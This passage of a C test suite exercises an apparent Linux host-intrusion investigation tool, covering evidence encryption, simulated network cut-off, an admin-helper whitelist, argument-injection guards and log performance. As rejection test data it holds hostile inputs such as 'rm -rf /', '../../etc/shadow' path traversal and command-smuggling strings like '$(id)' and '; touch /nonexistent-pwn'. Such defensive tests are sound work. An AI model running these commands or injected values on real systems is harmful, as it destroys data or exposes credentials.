		snprintf(cmd, sizeof cmd, "echo 'wrong' | gpg --batch --yes --pinentry-mode loopback --passphrase-fd 0 -d %s 2>/dev/null | tar -tz 2>/dev/null | grep -q README.txt", ev3.out_path);
		CHECK(system(cmd) != 0);
		snprintf(shaf, sizeof shaf, "%s.sha256", ev3.out_path);
		CHECK(intr_evidence_verify(ev3.out_path, shaf, msg, sizeof msg) == 0);
		unsetenv("GNUPGHOME");
	} else printf("  （沒有 gpg：略過加密測試；介面會說明需要安裝 gnupg）\n");
	tl_free(&tl);
	intr_result_free(&r);
	/* 處置：斷網與恢復只在測試模式記錄，不碰真實網路 */
	{
		char lg[900], m[300];
		snprintf(lg, sizeof lg, "%s/netlog.txt", T);
		unlink(lg);
		setenv("POMELO_INTR_FAKE_NET", "1", 1); setenv("POMELO_INTR_NETLOG", lg, 1);
		CHECK(intr_net_down(m, sizeof m) == 0 && intr_net_up(m, sizeof m) == 0);
		t = slurp(lg);
		CHECK(t && !strncmp(t, "down\nup\n", 8));
		free(t);
		IRespond rp2;
		intr_respond_probe(&rp2);
		CHECK(rp2.nmcli);
		unsetenv("POMELO_INTR_FAKE_NET"); unsetenv("POMELO_INTR_NETLOG");
		for (int i = 0; i < 6; i++) CHECK(intr_steps_text(i)[0] && strlen(intr_step_body(i)) > 40);
		CHECK(strstr(intr_step_body(0), "別關機") || strstr(intr_step_body(0), "關機"));
		CHECK(strstr(intr_step_body(2), "不含") && strstr(intr_step_body(2), "外部媒體"));
		CHECK(strstr(intr_step_body(1), "不依賴"));
	}
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- 管理員輔助程式 */
static void t_admin(void)
{
	SECTION("管理員輔助程式：操作白名單與參數驗證");
	FILE *devnull = fopen("/dev/null", "w");
	char *a1[] = { "rm", "-rf", "/" };
	CHECK(intr_admin_main(3, a1, devnull) == 2);
	char *a2[] = { "log", "../../etc/shadow" };
	CHECK(intr_admin_main(2, a2, devnull) == 2);
	char *a3[] = { "log", "auth", "10" };                 /* 秒數太小 */
	CHECK(intr_admin_main(3, a3, devnull) == 2);
	char *a4[] = { "log", "auth", "999999999" };           /* 秒數太大 */
	CHECK(intr_admin_main(3, a4, devnull) == 2);
	char *a5[] = { "log", "auth", "3600x" };
	CHECK(intr_admin_main(3, a5, devnull) == 2);
	char *a6[] = { "log", "auth", "3600", "extra" };
	CHECK(intr_admin_main(4, a6, devnull) == 2);
	char *a7[] = { "scan", "extra" };
	CHECK(intr_admin_main(2, a7, devnull) == 2);
	char *a8[] = { "log", "/etc/shadow" };
	CHECK(intr_admin_main(2, a8, devnull) == 2);
	char *a9[] = { "log", "auth.log" };
	CHECK(intr_admin_main(2, a9, devnull) == 2);
	CHECK(intr_admin_main(0, a1, devnull) == 2);
	char *a10[] = { "", "x" };
	CHECK(intr_admin_main(2, a10, devnull) == 2);
	/* 拒絕時沒有輸出任何東西 */
	char *mem; size_t ml;
	FILE *fm = open_memstream(&mem, &ml);
	intr_admin_main(3, a1, fm); intr_admin_main(2, a2, fm); intr_admin_main(2, a8, fm);
	fclose(fm);
	CHECK(ml == 0);
	free(mem);
	/* 合法的 log 操作：只輸出日誌行（用假根目錄），且不輸出別的檔案 */
	char R[700], D[700];
	fresh("root-adm", R); fresh("doc-adm", D);
	sh("mkdir -p %s/var/log && printf 'Nov 14 09:00:00 h sshd[1]: Failed password for x from 1.2.3.4 port 1\\n' > %s/var/log/auth.log && printf 'secret-not-a-log\\n' > %s/var/log/other", R, R, R);
	setenv("POMELO_DOCTOR_INTR_TEST", "1", 1); setenv("POMELO_DOCTOR_ROOT", R, 1);
	fm = open_memstream(&mem, &ml);
	char *ok[] = { "log", "auth", "86400" };
	CHECK(intr_admin_main(3, ok, fm) == 0);
	fclose(fm);
	CHECK(ml > 10 && strstr(mem, "Failed password") && !strstr(mem, "secret-not-a-log"));
	free(mem);
	unsetenv("POMELO_DOCTOR_INTR_TEST"); unsetenv("POMELO_DOCTOR_ROOT");
	fclose(devnull);
}

/* ---------------------------------------------------------------- 帶去封包分析器與網路探索 */
static void t_cross(void)
{
	SECTION("跨工具：封包分析器與網路探索的呼叫參數與注入防護（假的 pomelo-packets／pomelo-netscan 放在 PATH）");
	char fb[800], sp[900], lg[900];
	snprintf(fb, sizeof fb, "%s/fakecross", T);
	mkdir(fb, 0755);
	snprintf(lg, sizeof lg, "%s/cross.log", T);
	unlink(lg);
	const char *names[] = { "pomelo-packets", "pomelo-netscan" };
	for (int i = 0; i < 2; i++) {
		snprintf(sp, sizeof sp, "%s/%s", fb, names[i]);
		FILE *f = fopen(sp, "w");
		fprintf(f, "#!/bin/sh\nprintf '%%s\\n' \"$0\" >> '%s'\nfor a in \"$@\"; do printf 'ARG[%%s]\\n' \"$a\" >> '%s'; done\necho --- >> '%s'\n", lg, lg, lg);
		fclose(f);
		chmod(sp, 0755);
	}
	char old[3000];
	snprintf(old, sizeof old, "%s", getenv("PATH"));
	char np[3900];
	snprintf(np, sizeof np, "%s:%s", fb, old);
	setenv("PATH", np, 1);
	CHECK(intr_have_packets() && intr_have_netscan());
	char a[12][200];
	int n = intr_packets_argv("203.0.113.9", 1790000000, "xmrig 連到礦池", a, 12);
	CHECK(n == 10 && !strcmp(a[1], "--prepare") && !strcmp(a[2], "--capture-filter") && !strcmp(a[3], "host 203.0.113.9") && !strcmp(a[5], "ip.addr == 203.0.113.9") && !strcmp(a[7], "2026-09-21T14:13:20Z") && strstr(a[9], "由主機醫生帶入：xmrig"));
	n = intr_packets_argv("2001:db8::1", 1790000000, "x", a, 12);
	CHECK(n == 10 && !strcmp(a[5], "ipv6.addr == 2001:db8::1"));
	/* 注入：不合法的位址一律拒絕（分號、空白、$()、換行、過長、空字串） */
	const char *bad[] = { "1.2.3.4; rm -x", "1.2.3.4 or host 5.6.7.8", "$(id)", "1.2.3.4\nfoo", "", "1.2.3.256", "1.2.3", "../../etc", "`id`", "1.2.3.4' --note 'x", "fe80::1%eth0;id" };
	for (size_t i = 0; i < LEN(bad); i++) CHECK(intr_packets_argv(bad[i], 1790000000, "x", a, 12) < 0 && intr_netscan_argv(bad[i], a, 4) < 0 && intr_packets_open(bad[i], 1790000000, "x") == -1 && intr_netscan_open(bad[i]) == -1);
	CHECK(!intr_valid_iso8601("2026-11-14T08:30:00+08:00") && !intr_valid_iso8601("2026-11-14 08:30:00Z") && !intr_valid_iso8601("2026-11-14T08:30:00Z; id") && intr_valid_iso8601("2026-11-14T08:30:00Z") && !intr_valid_iso8601(NULL));
	/* 說明：控制字元、換行清掉，長度限制，UTF-8 不截半個字，引號與參數樣子的字串只是普通文字 */
	char nt[300];
	intr_clean_note("a\nb\r\tc\x01--prepare  \"quoted\" $(id) `x`", nt, sizeof nt);
	CHECK(!strchr(nt, '\n') && !strchr(nt, '\r') && !strchr(nt, '\t') && !strchr(nt, 1) && strstr(nt, "a b c --prepare"));
	char longn[1200];
	memset(longn, 0, sizeof longn);
	for (int i = 0; i < 300; i++) strcat(longn, "中");
	intr_clean_note(longn, nt, sizeof nt);
	CHECK(strlen(nt) <= 143 && strlen(nt) > 100);
	{ char t2[300]; snprintf(t2, sizeof t2, "%s", nt); intr_utf8_fix(t2); CHECK(!strcmp(t2, nt)); }
	/* 真的呼叫：參數原樣、一個一個傳（note 裡的東西不會被當成參數或 shell） */
	CHECK(intr_packets_open("203.0.113.9", 1790000000, "x\n--start-capture; touch /nonexistent-pwn") == 0);
	CHECK(intr_netscan_open("192.168.1.20") == 0);
	usleep(500000);
	char *t = slurp(lg);
	CHECK(t && strstr(t, "ARG[--prepare]") && strstr(t, "ARG[host 203.0.113.9]") && strstr(t, "ARG[ip.addr == 203.0.113.9]") && strstr(t, "ARG[--since]") && strstr(t, "ARG[2026-09-21T14:13:20Z]") && strstr(t, "ARG[--show-device]") && strstr(t, "ARG[192.168.1.20]"));
	CHECK(t && !strstr(t, "ARG[--start-capture") && !strstr(t, "ARG[--capture]") && strstr(t, "x --start-capture; touch /nonexistent-pwn"));
	CHECK(access("/nonexistent-pwn", F_OK) != 0);
	free(t);
	/* 沒有安裝：回 -2，不顯示 */
	setenv("PATH", "/nonexistent", 1);
	CHECK(!intr_have_packets() && !intr_have_netscan() && intr_packets_open("1.2.3.4", 1, "x") == -2 && intr_netscan_open("1.2.3.4") == -2);
	setenv("PATH", old, 1);
}

/* ---------------------------------------------------------------- journalctl 的上限與逾時 */
static void t_journal(void)
{
	SECTION("journalctl：參數含上限（-r -n）與過濾、輸出欄位縮小、總時間上限截斷（假的 journalctl 放在 PATH）");
	char fb[800], sp[900], lg[900];
	snprintf(fb, sizeof fb, "%s/fakejc", T);
	mkdir(fb, 0755);
	snprintf(lg, sizeof lg, "%s/jc.log", T);
	unlink(lg);
	snprintf(sp, sizeof sp, "%s/journalctl", fb);
	FILE *f = fopen(sp, "w");
	/* 記下參數；FAKE_JC_MODE=slow 時每 0.2 秒吐一行（模擬很大的 journal），否則一次吐 300 行 */
	fprintf(f, "#!/bin/sh\nprintf '%%s\\n' \"$*\" >> '%s'\nn=0\nwhile [ $n -lt ${FAKE_JC_LINES:-300} ]; do\n  n=$((n+1)); t=$(( $(date +%%s) - n ))\n  printf '{\"__REALTIME_TIMESTAMP\":\"%%s000000\",\"PRIORITY\":\"6\",\"SYSLOG_IDENTIFIER\":\"sshd\",\"_PID\":\"1\",\"MESSAGE\":\"Failed password for x from 1.2.3.4 port %%s ssh2\"}\\n' $t $n\n  [ \"$FAKE_JC_MODE\" = slow ] && sleep 0.2\ndone\n", lg);
	fclose(f);
	chmod(sp, 0755);
	char old[3000], np[3900];
	snprintf(old, sizeof old, "%s", getenv("PATH"));
	snprintf(np, sizeof np, "%s:%s", fb, old);
	setenv("PATH", np, 1);
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_INTR_JOURNAL");
	char D[700];
	fresh("doc-jc", D);
	setenv("POMELO_DOCTOR_DIR", D, 1);
	static volatile int cancel, prog;
	IFilter fl; intr_filter_default(&fl);
	fl.from = time(NULL) - 7 * 86400; fl.src_mask = 1u << LS_JOURNAL; fl.journal_lines = 250; fl.security = 1;
	IView *v = intr_view_new();
	CHECK(intr_view_load(v, &fl, NULL, &cancel, &prog) == 0);
	char *t = slurp(lg);
	CHECK(t && strstr(t, "-r") && strstr(t, "-n 250") && strstr(t, "--since @") && strstr(t, "-o json") && strstr(t, "--output-fields=") && strstr(t, "-t sshd") && strstr(t, "-t sudo") && strstr(t, "-t systemd-logind"));
	free(t);
	/* 行數上限：假的吐 300 行，上限 250 → 只讀 250 行並標示只讀了一部分 */
	long jl = 0;
	CHECK(intr_view_total(v) == 250 && intr_view_partial(v, &jl) && jl == 250);
	intr_view_free(v);
	/* 沒有上限問題（300 行 < 預設）：不標示 */
	unlink(lg);
	intr_filter_default(&fl);
	fl.from = time(NULL) - 86400; fl.src_mask = 1u << LS_JOURNAL;
	v = intr_view_new();
	intr_view_load(v, &fl, NULL, &cancel, &prog);
	t = slurp(lg);
	CHECK(t && strstr(t, "-n 100000") && !strstr(t, "-t sshd"));   /* 不是安全模式就不依程式名稱過濾；預設 10 萬行 */
	free(t);
	CHECK(intr_view_total(v) == 300 && !intr_view_partial(v, &jl));
	intr_view_free(v);
	/* 時間上限：很慢的 journalctl，2 秒就截斷，用已讀到的 */
	setenv("FAKE_JC_MODE", "slow", 1); setenv("FAKE_JC_LINES", "1000", 1);
	intr_filter_default(&fl);
	fl.from = time(NULL) - 86400; fl.src_mask = 1u << LS_JOURNAL; fl.time_limit = 2;
	v = intr_view_new();
	struct timespec a, b;
	clock_gettime(CLOCK_MONOTONIC, &a);
	CHECK(intr_view_load(v, &fl, NULL, &cancel, &prog) == 0);
	clock_gettime(CLOCK_MONOTONIC, &b);
	double el = (b.tv_sec - a.tv_sec) + (b.tv_nsec - a.tv_nsec) / 1e9;
	CHECK(el < 4.0 && el >= 1.8 && intr_view_partial(v, &jl) && jl > 3 && jl < 20 && intr_view_total(v) == jl);
	intr_view_free(v);
	/* 可取消 */
	static volatile int c2;
	c2 = 0;
	intr_filter_default(&fl);
	fl.from = time(NULL) - 86400; fl.src_mask = 1u << LS_JOURNAL;
	pid_t p = fork();
	if (p == 0) { usleep(700000); _exit(0); }
	v = intr_view_new();
	c2 = 1;
	clock_gettime(CLOCK_MONOTONIC, &a);
	CHECK(intr_view_load(v, &fl, NULL, &c2, &prog) != 0);
	clock_gettime(CLOCK_MONOTONIC, &b);
	CHECK((b.tv_sec - a.tv_sec) + (b.tv_nsec - a.tv_nsec) / 1e9 < 1.0);
	waitpid(p, NULL, 0);
	intr_view_free(v);
	unsetenv("FAKE_JC_MODE"); unsetenv("FAKE_JC_LINES");
	setenv("PATH", old, 1);
	unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- 效能（PERF=1） */
static long rss_kb(void)
{
	char *t = slurp("/proc/self/status");
	long v = 0;
	if (t) { char *p = strstr(t, "VmRSS:"); if (p) v = atol(p + 6); free(t); }
	return v;
}

static void t_perf(void)
{
	SECTION("效能：100 萬行日誌（建立索引、篩選、搜尋、捲動、記憶體）");
	char R[700], D[700], p[900];
	fresh("root-perf", R); fresh("doc-perf", D);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	sh("mkdir -p %s/var/log", R);
	time_t now = time(NULL);
	snprintf(p, sizeof p, "%s/var/log/auth.log", R);
	double t0 = now_s();
	write_authlog(p, 1, now - 3 * 86400, 1000000, 1);
	printf("  產生 100 萬行 auth.log 用了 %.1f 秒\n", now_s() - t0);
	struct stat st; stat(p, &st);
	IFilter f; intr_filter_default(&f); f.from = now - 6 * 86400;
	IView *v = intr_view_new();
	static volatile int cancel, prog;
	long rss0 = rss_kb();
	t0 = now_s();
	intr_view_load(v, &f, NULL, &cancel, &prog);
	double tl = now_s() - t0;
	long rss1 = rss_kb();
	t0 = now_s();
	long n = intr_view_filter(v, &f, NULL);
	double tf = now_s() - t0;
	CHECK(n == 1000000);
	printf("  檔案 %.0f MB；索引 100 萬行 %.2f 秒；篩選 %.3f 秒；RSS %ld → %ld MB（索引結構 %.0f MB）\n", st.st_size / 1048576.0, tl, tf, rss0 / 1024, rss1 / 1024, intr_view_mem(v) / 1048576.0);
	CHECK(tl < 8.0);
	/* 搜尋 ≤ 2 秒 */
	IFilter f2 = f;
	snprintf(f2.text, sizeof f2.text, "failed password 198.51.100.7 -admin3");
	t0 = now_s();
	long hits = intr_view_filter(v, &f2, NULL);
	double ts = now_s() - t0;
	printf("  全文搜尋（3 個詞，含排除）%.2f 秒，%ld 筆\n", ts, hits);
	CHECK(ts < 2.0 && hits > 0);
	snprintf(f2.text, sizeof f2.text, "zzzzzz-not-found");
	t0 = now_s();
	hits = intr_view_filter(v, &f2, NULL);
	ts = now_s() - t0;
	printf("  全文搜尋（沒有符合，掃完整份）%.2f 秒\n", ts);
	CHECK(ts < 2.0 && hits == 0);
	f2 = f; f2.security = 1; f2.ev_mask = EV_BIT(EV_FAIL_LOGIN) | EV_BIT(EV_OK_LOGIN);
	t0 = now_s();
	hits = intr_view_filter(v, &f2, NULL);
	printf("  只看安全事件（失敗＋成功登入）%.3f 秒，%ld 筆\n", now_s() - t0, hits);
	/* 捲動：隨機取 1000 個畫面（每個 40 行） */
	intr_view_filter(v, &f, NULL);
	t0 = now_s();
	srand(3);
	ILine l;
	for (int k = 0; k < 1000; k++) { long s0 = (long)(((double)rand() / RAND_MAX) * (n - 40)); for (int i = 0; i < 40; i++) intr_view_line(v, s0 + i, &l); }
	double tsc = now_s() - t0;
	printf("  隨機捲動 1000 個畫面（每個 40 行）共 %.3f 秒（每畫面 %.2f ms）\n", tsc, tsc);
	CHECK(tsc < 2.0);
	long rss2 = rss_kb();
	printf("  搜尋與捲動之後 RSS %ld MB\n", rss2 / 1024);
	CHECK(rss2 < 400 * 1024);
	intr_view_free(v);
	/* journald JSON 100 萬行 */
	snprintf(p, sizeof p, "%s/j1m.json", T);
	t0 = now_s();
	write_journal_json(p, now - 3 * 86400, 1000000);
	printf("  產生 100 萬行 journald JSON %.1f 秒（%.0f MB）\n", now_s() - t0, (stat(p, &st), st.st_size / 1048576.0));
	setenv("POMELO_INTR_JOURNAL", p, 1);
	unlink(R);
	snprintf(p, sizeof p, "%s/var/log/auth.log", R);
	unlink(p);
	v = intr_view_new();
	f.src_mask = 1u << LS_JOURNAL;
	t0 = now_s();
	intr_view_load(v, &f, NULL, &cancel, &prog);
	tl = now_s() - t0;
	n = intr_view_filter(v, &f, NULL);
	f2 = f; snprintf(f2.text, sizeof f2.text, "failed password -198.51.100.7");
	t0 = now_s();
	hits = intr_view_filter(v, &f2, NULL);
	ts = now_s() - t0;
	printf("  journald JSON：載入並正規化 %.2f 秒（%ld 行）；搜尋 %.2f 秒（%ld 筆）；RSS %ld MB\n", tl, n, ts, hits, rss_kb() / 1024);
	CHECK(n == 1000000 && ts < 2.0);
	intr_view_free(v);
	unsetenv("POMELO_INTR_JOURNAL"); unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

int main(int argc, char **argv)
{
	setlocale(LC_ALL, "C");
	setenv("TZ", "Asia/Taipei", 1);
	tzset();
	const char *tt = getenv("TESTTMP");
	snprintf(T, sizeof T, "%s/intr-test-%d", tt ? tt : "/tmp", (int)getpid());
	mkdir(T, 0700);
	char exe[600];
	const char *mk = getenv("MKROOT");
	if (mk) snprintf(MK, sizeof MK, "%s", mk);
	else { snprintf(exe, sizeof exe, "%s", argc > 0 ? argv[0] : "test/test-intr"); char *sl = strrchr(exe, '/'); if (sl) *sl = 0; else snprintf(exe, sizeof exe, "."); snprintf(MK, sizeof MK, "%s", exe); }
	setenv("HOME", T, 1);
	setenv("XDG_CACHE_HOME", T, 1);
	setenv("XDG_DATA_HOME", T, 1);
	const char *only = argc > 2 ? argv[2] : NULL;
#define RUN(name, fn) if (!only || !strcmp(only, name)) fn()
	RUN("hash", t_hash);
	RUN("redact", t_redact);
	RUN("utmp", t_utmp);
	RUN("scans", t_scans);
	RUN("integrity", t_integrity);
	RUN("logs", t_logs);
	RUN("timeline", t_timeline);
	RUN("evidence", t_evidence);
	RUN("admin", t_admin);
	RUN("cross", t_cross);
	RUN("journal", t_journal);
	if (getenv("PERF") || (only && !strcmp(only, "perf"))) t_perf();
	printf("\n通過 %d 項，失敗 %d 項\n", npass, nfail);
	intr_rmtree(T);
	return nfail ? 1 : 0;
}
